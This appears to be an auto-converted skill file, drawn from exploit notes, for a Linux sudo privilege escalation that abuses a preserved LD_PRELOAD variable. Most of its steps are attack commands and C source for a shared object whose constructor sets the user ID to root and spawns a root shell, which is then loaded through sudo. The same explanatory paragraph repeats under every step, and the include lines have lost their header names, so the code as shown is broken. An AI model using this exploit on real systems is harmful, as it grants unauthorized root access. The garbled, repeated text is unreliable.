---
id: challenge-sudo-privilege-escalation-by-overriding-shared-library-2b835b
name: sudo privilege escalation by overriding shared library
description: Check sudo commands. The below is the output example. If we find the sudo command keeps LD_PRELOAD environment, we can overwrite this variable to load our custome shared object and escalate the privileges. Also, we can replace the LD_PRELOAD with LD_LIBRARY_PATH. By the way, to list shared libraries required by the executable, use ldd command.
category: pwn
triggers: [sudo privilege escalation by overriding shared library, general, unknown, sudo, privilege, escalation, overriding, shared, library]
tools: []
artifacts: [.so]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-53d3e9a21793
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# sudo privilege escalation by overriding shared library

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-53d3e9a21793.json` (`TECH-0AFE9F5547F943CF`)
**Source validation:** `imported`

## When to use

- sudo privilege escalation by overriding shared library
- general
- Unknown

## Steps

### 1. Investigation

Check sudo commands. The below is the output example. If we find the sudo command keeps LD_PRELOAD environment, we can overwrite this variable to load our custome shared object and escalate the privileges. Also, we can replace the LD_PRELOAD with LD_LIBRARY_PATH. By the way, to list shared libraries required by the executable, use ldd command.

```bash
sudo -l
```

**Expected:** output example.

### 2. Investigation (command 2)

Check sudo commands. The below is the output example. If we find the sudo command keeps LD_PRELOAD environment, we can overwrite this variable to load our custome shared object and escalate the privileges. Also, we can replace the LD_PRELOAD with LD_LIBRARY_PATH. By the way, to list shared libraries required by the executable, use ldd command.

```bash
env_keep+=LD_PRELOAD

(ALL : ALL) NOPASSWD: somecmd
```

**Expected:** output example.

### 3. Investigation (command 3)

Check sudo commands. The below is the output example. If we find the sudo command keeps LD_PRELOAD environment, we can overwrite this variable to load our custome shared object and escalate the privileges. Also, we can replace the LD_PRELOAD with LD_LIBRARY_PATH. By the way, to list shared libraries required by the executable, use ldd command.

```bash
ldd somecmd
```

**Expected:** output example.

### 4. Exploitation

First off, create exploit.c under /tmp . The "constructor" attribute is a special type of function attribute in GCC. It tells the compiler to automatically call the function before the main function. Now compile the c program to shared object. We can execute command with setting the shared library to LD_PRELOAD variable then spawn the root shell.

```bash
#include 
#include 
#include 

void inject()__attribute__((constructor));

void inject() {
	unsetenv("LD_PRELOAD");
	setuid(0);
	setgid(0);
	system("/bin/bash");
}
```

### 5. Exploitation (command 2)

First off, create exploit.c under /tmp . The "constructor" attribute is a special type of function attribute in GCC. It tells the compiler to automatically call the function before the main function. Now compile the c program to shared object. We can execute command with setting the shared library to LD_PRELOAD variable then spawn the root shell.

```bash
# -fPIC: Generate Position Independent Code.
# -shared: Generate a shared library.
# -o: Output shared object.
gcc  -fPIC -shared -o exploit.so exploit.c
```

### 6. Exploitation (command 3)

First off, create exploit.c under /tmp . The "constructor" attribute is a special type of function attribute in GCC. It tells the compiler to automatically call the function before the main function. Now compile the c program to shared object. We can execute command with setting the shared library to LD_PRELOAD variable then spawn the root shell.

```bash
sudo LD_PRELOAD=/tmp/exploit.so somecmd
```

## Placeholders to review

`LD_PRELOAD`, `ALL`, `NOPASSWD`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
